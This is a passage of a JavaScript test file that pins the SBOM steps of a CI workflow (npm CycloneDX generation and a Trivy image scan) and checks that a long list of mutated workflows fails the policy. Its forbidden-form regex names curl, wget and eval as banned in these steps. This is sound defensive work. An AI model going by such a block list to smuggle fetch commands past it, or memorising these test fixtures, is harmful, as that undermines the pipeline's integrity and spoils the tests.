  const cosign = fs.readFileSync(path.join(REPO, 'scripts', 'install-cosign.sh'), 'utf8');
  assert.deepEqual(installerCacheProblems(trivy, 'install-trivy.sh'), []);
  assert.deepEqual(installerCacheProblems(cosign, 'install-cosign.sh'), []);
  const plants = [
    [trivy, 'mkdir -p "${RUNNER_TEMP:-/tmp}/trivy-cache/policy/content"'],
    [trivy, 'mkdir -p "$HOME/.cache/trivy/policy/content"'],
    [trivy, 'mkdir -p "$dest/../x"'],
    [cosign, 'mkdir -p "$RUNNER_TEMP/trivy-cache/policy/content"'],
    [cosign, 'export XDG_CACHE_HOME=/tmp/c'],
  ];
  for (const [src, line] of plants) assert.ok(installerCacheProblems(`${src}\n${line}\n`, 'x').length > 0, `planted line must fail: ${line}`);
});

// ---- Task 002-28 (AC-1.9): CycloneDX SBOMs, gate 11 (npm) and the image SBOM of gate 8 -----------------
// Both are pinned step by step (the whole executable content), like gate 9: exact step kinds, exact `uses` shapes, exact
// logical lines, no step keys other than name/run (or uses/with), no step env. Trivy 0.76.2 (pkg/flag/scan_flags.go and
// pkg/commands/app.go at the tag): `trivy image --scanners` accepts vuln, misconfig, secret, license and crypto (no `none`);
// `license` selects no vulnerability scan (initDB opens the DB only for `vuln`) and no misconfig scan (no checks bundle).
// A CycloneDX report with `--scanners` unset also disables security scanning; the explicit value keeps that if the default moves.
const SBOM_UPLOAD_USES = 'actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9';
const SBOM_NPM_FILE = 'sbom-npm.cdx.json';
const SBOM_IMG_FILE = 'sbom-sidecar-image.cdx.json';
const G11_GENERATE = `npm sbom --sbom-format cyclonedx --omit=dev > ${SBOM_NPM_FILE}`;
// a committed project .npmrc (`include=dev`) overrides --omit=dev: absent, and the jq line rejects a known dev dependency (typescript)
const G11_NO_NPMRC = 'test ! -e .npmrc';
const G11_JQ = `jq -e '.bomFormat == "CycloneDX" and (.components | length) > 0 and ([.components[].name] | index("typescript") == null)' ${SBOM_NPM_FILE}`;
const G8_CACHE = '"$RUNNER_TEMP/trivy-cache"';
const G8_TRIVY = `"$RUNNER_TEMP/bin/trivy" image --input "$RUNNER_TEMP/sidecar.tar" --format cyclonedx --output ${SBOM_IMG_FILE} --scanners license --skip-version-check --skip-db-update --skip-java-db-update --disable-telemetry --cache-dir ${G8_CACHE} --config "" --module-dir "$RUNNER_TEMP/trivy-cache/modules"`;
const G8_ABSENT_BEFORE = `test ! -e ${G8_CACHE}`;
// Trivy loads ./trivy.yaml unless `--config ""` (the flag's usage: an empty string disables loading; a non-empty missing path is an error in
// 0.76.2); the absence line is a belt. `--module-dir` lives inside the cache dir, which the pre-run absence line and the listing cover.
const G8_NO_CONFIG = ['test ! -e trivy.yaml'];
// a clean run leaves only the layer cache (pkg/cache/fs.go: <cache>/fanal): no db, java-db, policy or vex directory
const G8_LISTING = 'test "$(ls -A "$RUNNER_TEMP/trivy-cache")" = fanal';
const G8_JQ = `jq -e '.bomFormat == "CycloneDX" and (.components | length) > 0 and ([.components[].name] | index("onnxruntime") != null)' ${SBOM_IMG_FILE}`;
const SBOM_IMAGE_TAG = 'inguard-sidecar:smoke';
const sbomUpload = (name, file) => ({ uses: SBOM_UPLOAD_USES, with: { name, path: file, 'if-no-files-found': 'error', 'retention-days': 30 } });
const G11_SPEC = [
  { uses: 'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1', with: { 'persist-credentials': false } },
  { uses: 'actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1', with: { 'node-version': '24' } },
  { label: 'Install the locked dependencies', lines: ['npm ci --ignore-scripts --no-audit'], extra: { 'timeout-minutes': 10 } },
  { label: 'Generate the CycloneDX SBOM', lines: [G11_NO_NPMRC, G11_GENERATE] },
  { label: 'Assert the npm SBOM', lines: [G11_JQ] },
  sbomUpload('sbom-npm', SBOM_NPM_FILE),
];
// The five steps of job `container` before the image SBOM steps, pinned like gate 9 (kinds, `uses` shapes, keys, logical lines): any earlier
// code that could rewrite a Trivy input (config, module dir, cache, the saved tar, the tool) or retag the tested image is a diff here.
const G8_PRE = [
  { uses: 'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1', with: { 'persist-credentials': false } },
  { uses: 'actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0', with: { 'python-version': '3.12' } },
  { label: 'Python venv (builds the synthetic ONNX fixture)', lines: [
    'python -m venv .venv',
    '.venv/bin/python -m pip install --require-hashes --only-binary=:all: -r scripts/requirements-pip.lock',
    '.venv/bin/python -m pip install --require-hashes --only-binary=:all: -r ci/locks/dev-cp312.lock',
    '.venv/bin/python -m pip install --require-hashes --only-binary=:all: -r docker/requirements-build.lock',
    '.venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .',
  ] },
  { label: 'Base-image digest freshness (advisory', extra: { 'continue-on-error': true }, lines: [
    'PINNED="$(grep -m1 \'^ARG PYTHON_IMAGE=\' docker/sidecar.Dockerfile | sed -E \'s/.*@(sha256:[0-9a-f]{64}).*/\\1/\')"',
    'CURRENT="$(docker buildx imagetools inspect python:3.12-slim --format \'{{json .Manifest.Digest}}\' | tr -d \'"\')"',
    'echo "pinned : $PINNED"',
    'echo "current: $CURRENT"',
    'if [ "$PINNED" != "$CURRENT" ]; then',
    'echo "::warning title=sidecar base image digest::python:3.12-slim moved ($PINNED -> $CURRENT). Review and refresh ARG PYTHON_IMAGE in docker/sidecar.Dockerfile."',
    'fi',
  ] },
  { label: 'Build and run the hardened sidecar container smoke', lines: ['bash docker/test-sidecar-container.sh'] },
];
const G8_SPEC = [
  { label: 'Verified cosign and trivy installers', lines: ['bash scripts/install-cosign.sh "$RUNNER_TEMP/bin"', 'bash scripts/install-trivy.sh "$RUNNER_TEMP/bin"'] },
  { label: 'Sidecar image SBOM', lines: [G8_ABSENT_BEFORE, ...G8_NO_CONFIG, `docker save ${SBOM_IMAGE_TAG} -o "$RUNNER_TEMP/sidecar.tar"`, G8_TRIVY, G8_LISTING] },
  { label: 'Assert the image SBOM', lines: [G8_JQ] },
  sbomUpload('sbom-sidecar-image', SBOM_IMG_FILE),
];
const SBOM_FORBIDDEN_RE = /\|\|\s*(?:true|:)|\bcurl\b|\bwget\b|\beval\b|--insecure|--offline-scan|--scanners\s+(?!license(?:\s|$))|--list-all-pkgs/;
const SIDECAR_SH = fs.readFileSync(path.join(REPO, 'docker', 'test-sidecar-container.sh'), 'utf8');

/** Steps must equal the spec: kinds, exact keys, `uses` (comment stripped by the YAML parser) plus `with`, name prefix and logical lines. */
function pinnedStepsProblems(steps, spec, where) {
  const out = [];
  if (steps.length !== spec.length) out.push(`${where}: expected ${spec.length} steps, found ${steps.length}`);
  spec.forEach((want, i) => {
    const got = steps[i];
    if (!got) { out.push(`${where}: missing step ${want.label ?? want.uses}`); return; }
    if (want.uses) {
      if (JSON.stringify(Object.keys(got).sort()) !== '["uses","with"]' || JSON.stringify({ uses: got.uses, with: got.with }) !== JSON.stringify(want)) out.push(`${where}: step ${i} must be exactly ${JSON.stringify(want)}; got ${JSON.stringify(got)}`);
      return;
    }
    if (typeof got.run !== 'string') { out.push(`${where}: step ${i} must be a run step "${want.label}"`); return; }
    if (!(got.name ?? '').startsWith(want.label)) out.push(`${where}: step ${i} must be named "${want.label}...": ${got.name}`);
    const lines = scriptLogical(got.run);
    if (JSON.stringify(lines) !== JSON.stringify(want.lines)) out.push(`${want.label}: lines differ.\n got: ${JSON.stringify(lines)}\n want: ${JSON.stringify(want.lines)}`);
    const extra = Object.keys(got).filter((k) => !['name', 'run', ...Object.keys(want.extra ?? {})].includes(k));
    for (const [k, v] of Object.entries(want.extra ?? {})) if (JSON.stringify(got[k]) !== JSON.stringify(v)) out.push(`${want.label}: ${k} must be ${JSON.stringify(v)}, got ${JSON.stringify(got[k])}`);
    if (extra.length > 0) out.push(`${want.label}: step key ${extra.join(', ')} is not allowed (no env, if, continue-on-error, shell, working-directory)`);
  });
  for (const s of steps) for (const l of linesOfScripts([s.run ?? '', ...Object.values(s.with ?? {}).map(String), s.uses ?? ''])) if (SBOM_FORBIDDEN_RE.test(l)) out.push(`forbidden form in an SBOM step: ${l}`);
  return out;
}

/** Gate 11 (`sbom-npm`) and the four trailing steps of gate 8 (`container`); `sidecarSh` supplies the image tag the smoke script builds. */
function sbomProblems(yamlText, sidecarSh = SIDECAR_SH) {
  const out = [];
  const doc = YAML.parse(yamlText);
  const j11 = doc.jobs?.['sbom-npm'];
  if (!j11) out.push('job sbom-npm is missing');
  else {
    if (j11.name !== 'gate 11 - npm SBOM (CycloneDX)') out.push(`gate 11 job name: ${j11.name}`);
    if (j11['runs-on'] !== 'ubuntu-24.04') out.push(`gate 11 runs-on: ${j11['runs-on']}`);
    if (j11['timeout-minutes'] !== 15) out.push(`gate 11 timeout-minutes: ${j11['timeout-minutes']}`);
    const keys = Object.keys(j11).sort().join(',');
    if (keys !== 'name,runs-on,steps,timeout-minutes') out.push(`gate 11 job keys must be exactly name, runs-on, steps, timeout-minutes; got ${keys}`);
    out.push(...pinnedStepsProblems(stepsOf(j11), G11_SPEC, 'gate 11'));
  }
  const j8 = doc.jobs?.container;
  if (!j8) out.push('job container is missing');
  else {
    const steps = stepsOf(j8);
    if (j8.name !== 'gate 8 - sidecar container smoke' || j8['runs-on'] !== 'ubuntu-24.04' || j8['timeout-minutes'] !== 45 || Object.keys(j8).sort().join(',') !== 'name,runs-on,steps,timeout-minutes') out.push(`gate 8 job header must be exactly name, runs-on ubuntu-24.04, timeout-minutes 45, steps; got ${JSON.stringify({ ...j8, steps: undefined })}`);
    out.push(...pinnedStepsProblems(steps.slice(0, Math.max(0, steps.length - G8_SPEC.length)), G8_PRE, 'gate 8 pre-steps'));
    const buildAt = steps.findIndex((s) => (s.name ?? '').startsWith('Build and run the hardened sidecar container smoke'));
    if (buildAt < 0) out.push('gate 8: the build-and-smoke step is missing');
    else {
      const b = steps[buildAt];
      if (JSON.stringify(Object.keys(b).sort()) !== '["name","run"]') out.push(`gate 8: the build-and-smoke step must have only name and run (no env such as INGUARD_SIDECAR_IMAGE, if, working-directory); got ${Object.keys(b).join(', ')}`);
      if (JSON.stringify(scriptLogical(b.run)) !== JSON.stringify(['bash docker/test-sidecar-container.sh'])) out.push(`gate 8: the build-and-smoke step must be exactly the one line bash docker/test-sidecar-container.sh; got ${JSON.stringify(scriptLogical(b.run))}`);
    }
    // nothing else in the job (or the workflow) may produce, retag, load or select the image the smoke builds and tests
    if (/INGUARD_SIDECAR_IMAGE/.test(yamlText)) out.push('INGUARD_SIDECAR_IMAGE must not appear in ci.yml (the smoke builds its default tag)');
    for (const s of steps) for (const l of scriptLogical(s.run ?? '')) if (/\bdocker\s+(?:image\s+)?(?:tag|pull|load|import|commit|build|rmi)\b/.test(l)) out.push(`gate 8: a docker ${l.match(/docker\s+(?:image\s+)?(\w+)/)[1]} line outside the smoke script could replace the tested image: ${l}`);
    // Trivy reads ./trivy.yaml and $HOME/.trivy/modules: no step before the SBOM step may name them (the runtime absence lines catch every other spelling)
    for (const st of steps.slice(0, Math.max(0, steps.length - G8_SPEC.length))) for (const l of scriptLogical(st.run ?? '')) if (/trivy\.yaml|\.trivy\b|trivy-no-modules|trivy-cache/.test(l)) out.push(`gate 8: a step before the image SBOM names a Trivy config, module or cache path: ${l}`);
    if (buildAt >= 0 && buildAt !== steps.length - 1 - G8_SPEC.length) out.push(`gate 8: the image SBOM steps must be exactly the ${G8_SPEC.length} steps after the build-and-smoke step (build at ${buildAt} of ${steps.length})`);
    out.push(...pinnedStepsProblems(steps.slice(-G8_SPEC.length), G8_SPEC, 'gate 8'));
  }
  // the tag docker saves is the one the smoke script builds (default of INGUARD_SIDECAR_IMAGE)
  const scriptTag = /^IMAGE="\$\{INGUARD_SIDECAR_IMAGE:-([^}"]+)\}"$/m.exec(sidecarSh)?.[1];
  const saved = [...yamlText.matchAll(/^\s*docker save (\S+) -o /gm)].map((m) => m[1]);
  if (!scriptTag) out.push('docker/test-sidecar-container.sh: IMAGE default tag not found');
  else if (saved.length !== 1 || saved[0] !== scriptTag) out.push(`docker save tag [${saved.join(', ')}] must be the smoke script's tag ${scriptTag}`);
  if (SBOM_IMAGE_TAG !== scriptTag) out.push(`the pinned tag ${SBOM_IMAGE_TAG} differs from the smoke script's ${scriptTag}`);
  return out;
}

test('Task 002-28 (AC-1.9): gate 11 and the gate 8 image SBOM steps pass the structural test, the policy rules and the surface pin', () => {
  assert.deepEqual(sbomProblems(text), []);
  assert.deepEqual(gateProblems(text), []);
  assert.deepEqual(surfaceProblems(text), []);
  assert.ok(jobs['sbom-npm'] && !('sbom-npm-sample' in jobs) && !('tool-scan' in jobs), 'the synthetic Task 002-26 jobs stay out of ci.yml');
  assert.deepEqual(checkovSchemaProblems(wf), []);
  assert.equal(wf.permissions && Object.keys(wf.permissions).join(), 'contents', 'no attestations or id-token scope: checkov drops a workflow outside its schema');
  // the trivy line stays inside the tool table of the policy layer: only bin/trivy under $RUNNER_TEMP
  assert.ok(text.includes(G8_TRIVY));
  // every flag of the image SBOM run exists in Trivy 0.76.2 (verified against pkg/flag at the tag; see the section comment)
  for (const flag of ['--input', '--format cyclonedx', '--output', '--scanners license', '--skip-version-check', '--skip-db-update', '--skip-java-db-update', '--disable-telemetry', '--cache-dir']) assert.ok(G8_TRIVY.includes(flag), flag);
});

const JQ_OK = spawnSync('jq', ['--version'], { encoding: 'utf8' }).status === 0;
/** The real `jq -e` line of ci.yml is run (cwd = a temp dir holding the sample) so a mutation of the line changes the verdict. */
function runStepLine(line, files, extraEnv = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'inguard-sbom-'));
  try {
    for (const [name, body] of Object.entries(files)) {
      fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
      fs.writeFileSync(path.join(dir, name), body);
    }
    return spawnSync('bash', ['-c', line.replaceAll('$RUNNER_TEMP', dir.replace(/\\/g, '/'))], { cwd: dir, encoding: 'utf8', env: { ...process.env, ...extraEnv } }).status;
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}
const stepLines = (jobName, label) => scriptLogical(stepNamed(jobs[jobName], new RegExp(`^${label}`)).run);

test('Task 002-28 TC-UNIT-01 behaviour: the real jq lines pass a valid SBOM and fail an empty, mislabelled, nameless or non-JSON one', { skip: JQ_OK || process.env.CI ? false : 'jq is not installed (CI has it, and fails here without it)' }, () => {
  const [npmLine] = stepLines('sbom-npm', 'Assert the npm SBOM');
  const [imgLine] = stepLines('container', 'Assert the image SBOM');
  const cdx = (components, extra = {}) => JSON.stringify({ bomFormat: 'CycloneDX', specVersion: '1.6', components, ...extra });
  const npmCases = [
    [cdx([{ type: 'library', name: 'ajv' }]), 0, 'valid'],
    [cdx([{ type: 'library', name: 'ajv' }, { type: 'library', name: 'typescript' }]), 1, 'a dev dependency (typescript) leaked in'],
    [cdx([]), 1, 'empty components'],
    [JSON.stringify({ bomFormat: 'CycloneDX' }), 1, 'no components key'],
    [JSON.stringify({ bomFormat: 'SPDX', components: [{ name: 'ajv' }] }), 1, 'wrong bomFormat'],
    [JSON.stringify({ components: [{ name: 'ajv' }] }), 1, 'no bomFormat'],
    ['', 4, 'empty file'],
    ['not json', 2, 'not JSON'],
  ];
  for (const [body, status, what] of npmCases) {
    const got = runStepLine(npmLine, { [SBOM_NPM_FILE]: body });
    assert.ok(status === 0 ? got === 0 : got !== 0, `npm SBOM ${what}: exit ${got}`);
  }
  const imgCases = [
    [cdx([{ name: 'onnxruntime' }, { name: 'numpy' }]), true, 'valid'],
    [cdx([{ name: 'numpy' }]), false, 'no onnxruntime'],
    [cdx([{ name: 'onnxruntime-extensions' }]), false, 'only a lookalike name'],
    [cdx([{ name: 'numpy' }], { metadata: { component: { name: 'onnxruntime' } } }), false, 'onnxruntime only as the described image'],
    [cdx([]), false, 'empty components'],
    [JSON.stringify({ bomFormat: 'SPDX', components: [{ name: 'onnxruntime' }] }), false, 'wrong bomFormat'],
    ['', false, 'empty file'],
  ];
  for (const [body, ok, what] of imgCases) {
    const got = runStepLine(imgLine, { [SBOM_IMG_FILE]: body });
    assert.ok(ok ? got === 0 : got !== 0, `image SBOM ${what}: exit ${got}`);
  }
});

test('Task 002-28 AC-1.9 behaviour: the absence and listing lines of the real step fail on a planted config, module dir, database, Java DB, checks or vex directory', () => {
  const lines = stepLines('container', 'Sidecar image SBOM');
  const before = lines.find((l) => l === G8_ABSENT_BEFORE);
  const listing = lines.find((l) => l === G8_LISTING);
  const [noConfig] = G8_NO_CONFIG.map((c) => lines.find((l) => l === c));
  assert.ok(before && listing && noConfig);
  // before the run: an absent cache passes, any existing path (even an empty directory) fails
  assert.equal(runStepLine(before, {}), 0);
  assert.notEqual(runStepLine(before, { 'trivy-cache/fanal/fanal.db': 'x' }), 0);
  // ./trivy.yaml (the default --config)
  assert.equal(runStepLine(noConfig, {}), 0);
  assert.notEqual(runStepLine(noConfig, { 'trivy.yaml': 'pkg:\n  types: [library]\n' }), 0);
  // a module dir inside the cache (the --module-dir value) is caught by the pre-run line and by the listing
  assert.notEqual(runStepLine(before, { 'trivy-cache/modules/m.wasm': 'x' }), 0);
  assert.notEqual(runStepLine(listing, { 'trivy-cache/fanal/fanal.db': 'x', 'trivy-cache/modules/m.wasm': 'x' }), 0);
  // after the run: exactly `fanal` passes; any other entry, or nothing, fails
  assert.equal(runStepLine(listing, { 'trivy-cache/fanal/fanal.db': 'x' }), 0);
  for (const d of ['db', 'java-db', 'policy', 'vex', 'fanal-extra']) assert.notEqual(runStepLine(listing, { 'trivy-cache/fanal/fanal.db': 'x', [`trivy-cache/${d}/x`]: 'y' }), 0, `planted ${d}`);
  assert.notEqual(runStepLine(listing, { 'trivy-cache/db/trivy.db': 'x' }), 0, 'no fanal at all');
  assert.notEqual(runStepLine(listing, { 'trivy-cache/.hidden': 'x', 'trivy-cache/fanal/fanal.db': 'x' }), 0, 'hidden entry');
});

test('Task 002-28 mutants (in memory, ci.yml and the smoke script): each fails sbomProblems for its intended reason and moves the committed surface', () => {
  const G11_AT = text.indexOf('\n  sbom-npm:\n');
  const G8_AT = text.indexOf('      # Image SBOM (Task 002-28');
  const G8_END = text.indexOf('\n  # ---- Gate 10');
  assert.ok(G11_AT > 0 && G8_AT > 0 && G8_END > G8_AT);
  const inG11 = (from, to) => text.slice(0, G11_AT) + mutate(text.slice(G11_AT), from, to);
  const inG8 = (from, to) => text.slice(0, G8_AT) + mutate(text.slice(G8_AT, G8_END), from, to) + text.slice(G8_END);
  const trivy = (from, to) => inG8(from, to);
  const flagOff = (flag) => trivy(` ${flag}`, '');
  const BUILD = '      - name: Build and run the hardened sidecar container smoke\n        run: bash docker/test-sidecar-container.sh\n';
  const G8_BLOCK = text.slice(G8_AT, G8_END + 1);
  const UP8 = `      - uses: ${SBOM_UPLOAD_USES} # v7.0.2\n        with:\n          name: sbom-sidecar-image\n          path: ${SBOM_IMG_FILE}\n          if-no-files-found: error\n          retention-days: 30\n`;
  const UP11 = UP8.replace('sbom-sidecar-image', 'sbom-npm').replace(SBOM_IMG_FILE, SBOM_NPM_FILE);
  assert.ok(text.includes(UP8) && text.includes(UP11));
  const A = '          ';
  const L = (l) => `${A}${l}\n`;
  const GEN_STEP = `      - name: Generate the CycloneDX SBOM (production dependencies only)\n        run: |\n          ${G11_NO_NPMRC}\n          ${G11_GENERATE}\n`;
  const ASSERT11 = `      - name: Assert the npm SBOM is CycloneDX, non-empty and holds no dev dependency\n        run: ${G11_JQ}\n`;
  const ASSERT8 = `      - name: Assert the image SBOM is CycloneDX, non-empty and names onnxruntime\n        run: ${G8_JQ}\n`;
  assert.ok(text.includes(GEN_STEP) && text.includes(ASSERT11) && text.includes(ASSERT8));
  const VENV_LAST = '          .venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .\n      - name: Base-image digest';
  const inVenv = (line) => mutate(text, VENV_LAST, VENV_LAST.replace('-e .\n', `-e .\n          ${line}\n`));
  const inAdv = (line) => mutate(text, '          echo "pinned : $PINNED"\n', `          ${line}\n          echo "pinned : $PINNED"\n`);
  const TRIVY_HEAD = '      - name: Sidecar image SBOM (CycloneDX; empty cache, no database or checks download)\n        run:';
  const NPM_CI = '      - name: Install the locked dependencies without lifecycle scripts\n        run: npm ci --ignore-scripts --no-audit\n        timeout-minutes: 10\n';
  // [name, mutated ci.yml, reason, optional smoke script override]
  const mutants = [
    // ---- gate 11
    ['npm sbom without --omit=dev', inG11(' --omit=dev', ''), /Generate the CycloneDX SBOM: lines differ/],
    ['npm sbom --omit=optional only', inG11('--omit=dev', '--omit=optional'), /Generate the CycloneDX SBOM: lines differ/],
    ['npm sbom as spdx', inG11('--sbom-format cyclonedx', '--sbom-format spdx'), /Generate the CycloneDX SBOM: lines differ/],
    ['npm sbom output discarded', inG11(`${G11_GENERATE}`, `${G11_GENERATE.replace(`> ${SBOM_NPM_FILE}`, '> /dev/null')}`), /Generate the CycloneDX SBOM: lines differ/],
    ['npm sbom failure swallowed', inG11(G11_GENERATE, `${G11_GENERATE} || true`), /lines differ|forbidden form/],
    ['npm ci without --ignore-scripts', inG11('run: npm ci --ignore-scripts --no-audit', 'run: npm ci --no-audit'), /Install the locked dependencies: lines differ/],
    ['npm install instead of npm ci', inG11('run: npm ci --ignore-scripts --no-audit', 'run: npm install --ignore-scripts --no-audit'), /Install the locked dependencies: lines differ/],
    ['gate 11 jq without the components check', inG11(' and (.components | length) > 0', ''), /Assert the npm SBOM: lines differ/],
    ['gate 11 jq without the bomFormat check', inG11('.bomFormat == "CycloneDX" and ', ''), /Assert the npm SBOM: lines differ/],
    ['gate 11 jq without -e', inG11('jq -e ', 'jq '), /Assert the npm SBOM: lines differ/],
    ['gate 11 jq swallowed', inG11(G11_JQ, `${G11_JQ} || true`), /lines differ|forbidden form/],
    ['gate 11 jq reads another file', inG11(`== null)' ${SBOM_NPM_FILE}`, "== null)' package.json"), /Assert the npm SBOM: lines differ/],
    ['gate 11 jq step removed', inG11(ASSERT11, ''), /expected 6 steps, found 5/],
    ['gate 11 jq before the generation', inG11(`${GEN_STEP}${ASSERT11}`, `${ASSERT11}${GEN_STEP}`), /must be named|lines differ/],
    ['gate 11 upload removed', inG11(UP11, ''), /expected 6 steps, found 5/],
    ['gate 11 upload of another path', inG11(`path: ${SBOM_NPM_FILE}`, 'path: package.json'), /step 5 must be exactly/],
    ['gate 11 upload under another name', inG11('name: sbom-npm\n', 'name: sbom\n'), /step 5 must be exactly/],
    ['gate 11 upload silent on a missing file', inG11('if-no-files-found: error', 'if-no-files-found: warn'), /step 5 must be exactly/],
    ['gate 11 upload by a floating tag', inG11(`${SBOM_UPLOAD_USES} # v7.0.2`, 'actions/upload-artifact@v4'), /step 5 must be exactly/],
    ['gate 11 assert step conditional', inG11(ASSERT11, ASSERT11.replace('        run:', '        if: always()\n        run:')), /step key if is not allowed/],
    ['gate 11 assert step non-blocking', inG11(ASSERT11, ASSERT11.replace('        run:', '        continue-on-error: true\n        run:')), /step key continue-on-error is not allowed/],
    ['gate 11 generate step with an env', inG11(GEN_STEP, GEN_STEP.replace('        run:', "        env:\n          NPM_CONFIG_OMIT: ''\n        run:")), /step key env is not allowed/],
    ['gate 11 step with another shell', inG11(GEN_STEP, GEN_STEP.replace('        run:', '        shell: sh\n        run:')), /step key shell is not allowed/],
    ['gate 11 job conditional', inG11('    name: gate 11 - npm SBOM (CycloneDX)\n', '    name: gate 11 - npm SBOM (CycloneDX)\n    if: false\n'), /job keys must be exactly/],
    ['gate 11 job renamed', inG11('name: gate 11 - npm SBOM (CycloneDX)', 'name: gate 11 - npm SBOM'), /gate 11 job name/],
    ['gate 11 job removed (renamed key)', mutate(text, '\n  sbom-npm:\n', '\n  sbom-npm-renamed:\n'), /job sbom-npm is missing/],
    ['gate 11 setup-node 22', inG11("node-version: '24'", "node-version: '22'"), /step 1 must be exactly/],
    ['gate 11 extra install step', inG11(NPM_CI, `${NPM_CI}      - run: npm install\n`), /expected 6 steps, found 7/],
    ['.npmrc absence check dropped', inG11(`          ${G11_NO_NPMRC}\n`, ''), /Generate the CycloneDX SBOM: lines differ/],
    ['.npmrc absence check made soft', inG11(G11_NO_NPMRC, `${G11_NO_NPMRC} || true`), /lines differ|forbidden form/],
    ['.npmrc absence check after the generation', inG11(`          ${G11_NO_NPMRC}\n          ${G11_GENERATE}\n`, `          ${G11_GENERATE}\n          ${G11_NO_NPMRC}\n`), /Generate the CycloneDX SBOM: lines differ/],
    ['gate 11 jq without the dev-dependency check', inG11(' and ([.components[].name] | index("typescript") == null)', ''), /Assert the npm SBOM: lines differ/],
    ['gate 11 jq dev-dependency check inverted', inG11('index("typescript") == null', 'index("typescript") != null'), /Assert the npm SBOM: lines differ/],
    ['gate 11 jq dev-dependency check on another package', inG11('index("typescript") == null', 'index("left-pad") == null'), /Assert the npm SBOM: lines differ/],
    // ---- gate 8: the Trivy run
    ['image SBOM without --skip-version-check', flagOff('--skip-version-check'), /Sidecar image SBOM: lines differ/],
    ['image SBOM without --skip-db-update', flagOff('--skip-db-update'), /Sidecar image SBOM: lines differ/],
    ['image SBOM without --skip-java-db-update', flagOff('--skip-java-db-update'), /Sidecar image SBOM: lines differ/],
    ['image SBOM without --disable-telemetry', flagOff('--disable-telemetry'), /Sidecar image SBOM: lines differ/],
    ['image SBOM without --cache-dir (the default cache)', flagOff(`--cache-dir ${G8_CACHE}`), /Sidecar image SBOM: lines differ/],
    ['image SBOM with the cache elsewhere', trivy(`--cache-dir ${G8_CACHE}`, '--cache-dir "$RUNNER_TEMP/other-cache"'), /Sidecar image SBOM: lines differ/],
    ['image SBOM without --scanners (default scanners)', flagOff('--scanners license'), /Sidecar image SBOM: lines differ/],
    ['image SBOM scanning vulnerabilities', trivy('--scanners license', '--scanners vuln'), /Sidecar image SBOM: lines differ|forbidden form/],
    ['image SBOM scanning vuln and license', trivy('--scanners license', '--scanners vuln,license'), /Sidecar image SBOM: lines differ|forbidden form/],
    ['image SBOM scanning misconfig (checks bundle)', trivy('--scanners license', '--scanners misconfig'), /Sidecar image SBOM: lines differ|forbidden form/],
    ['image SBOM as spdx-json', trivy('--format cyclonedx', '--format spdx-json'), /Sidecar image SBOM: lines differ/],
    ['image SBOM from the registry, not the saved tar', trivy('--input "$RUNNER_TEMP/sidecar.tar"', 'inguard-sidecar:smoke'), /Sidecar image SBOM: lines differ/],
    ['image SBOM written elsewhere', trivy(`--output ${SBOM_IMG_FILE}`, '--output "$RUNNER_TEMP/sbom.json"'), /Sidecar image SBOM: lines differ/],
    ['image SBOM Trivy failure swallowed', trivy(`"$RUNNER_TEMP/trivy-cache/modules"\n`, `"$RUNNER_TEMP/trivy-cache/modules" || true\n`), /lines differ|forbidden form/],
    ['image SBOM with --offline-scan added', trivy(`--cache-dir ${G8_CACHE}`, `--offline-scan --cache-dir ${G8_CACHE}`), /Sidecar image SBOM: lines differ|forbidden form/],
    ['image SBOM Trivy from the PATH', trivy('"$RUNNER_TEMP/bin/trivy" image', 'trivy image'), /Sidecar image SBOM: lines differ/],
    // ---- gate 8: the proof that nothing was downloaded
    ['cache absence check before the run dropped', trivy(L(G8_ABSENT_BEFORE), ''), /Sidecar image SBOM: lines differ/],
    ['cache absence check weakened to -d', trivy(G8_ABSENT_BEFORE, 'test ! -d "$RUNNER_TEMP/trivy-cache"'), /Sidecar image SBOM: lines differ/],
    ['trivy.yaml absence check dropped', trivy(L(G8_NO_CONFIG[0]), ''), /Sidecar image SBOM: lines differ/],
    ['--config "" dropped (./trivy.yaml would load)', flagOff('--config ""'), /Sidecar image SBOM: lines differ/],
    ['--config "" replaced by a path', trivy(' --config ""', ' --config "$RUNNER_TEMP/none.yaml"'), /Sidecar image SBOM: lines differ/],
    ['trivy.yaml absence check made soft', trivy(G8_NO_CONFIG[0], `${G8_NO_CONFIG[0]} || true`), /lines differ|forbidden form/],
    ['both config absence checks moved after the Trivy run', trivy(G8_NO_CONFIG.map(L).join(''), '').replace(L(G8_TRIVY), `${L(G8_TRIVY)}${G8_NO_CONFIG.map(L).join('')}`), /Sidecar image SBOM: lines differ/],
    ['config absence checks weakened to the HOME one only (trivy.yaml of the workspace allowed)', trivy(L(G8_NO_CONFIG[0]), L('test ! -e "$HOME/trivy.yaml"')), /Sidecar image SBOM: lines differ/],
    ['--module-dir dropped (default $HOME/.trivy/modules)', flagOff('--module-dir "$RUNNER_TEMP/trivy-cache/modules"'), /Sidecar image SBOM: lines differ/],
    ['--module-dir pointing at the workspace', trivy('"$RUNNER_TEMP/trivy-cache/modules"', 'modules'), /Sidecar image SBOM: lines differ/],
    ['--module-dir pointing outside the cache', trivy('"$RUNNER_TEMP/trivy-cache/modules"', '"$RUNNER_TEMP/trivy-no-modules"'), /Sidecar image SBOM: lines differ/],
    ['--config added (an explicit missing file is an error in 0.76.2)', trivy(`--cache-dir ${G8_CACHE}`, `--config "$RUNNER_TEMP/none.yaml" --cache-dir ${G8_CACHE}`), /Sidecar image SBOM: lines differ/],
    ['listing check dropped', trivy(L(G8_LISTING), ''), /Sidecar image SBOM: lines differ/],
    ['listing loosened to db only', trivy(G8_LISTING, 'test ! -e "$RUNNER_TEMP/trivy-cache/db"'), /Sidecar image SBOM: lines differ/],
    ['listing loosened (ls without -A)', trivy(G8_LISTING, G8_LISTING.replace('ls -A', 'ls')), /Sidecar image SBOM: lines differ/],
    ['listing compares to another name', trivy(G8_LISTING, G8_LISTING.replace('= fanal', '= db')), /Sidecar image SBOM: lines differ/],
    ['listing check made soft', trivy(G8_LISTING, `${G8_LISTING} || true`), /lines differ|forbidden form/],
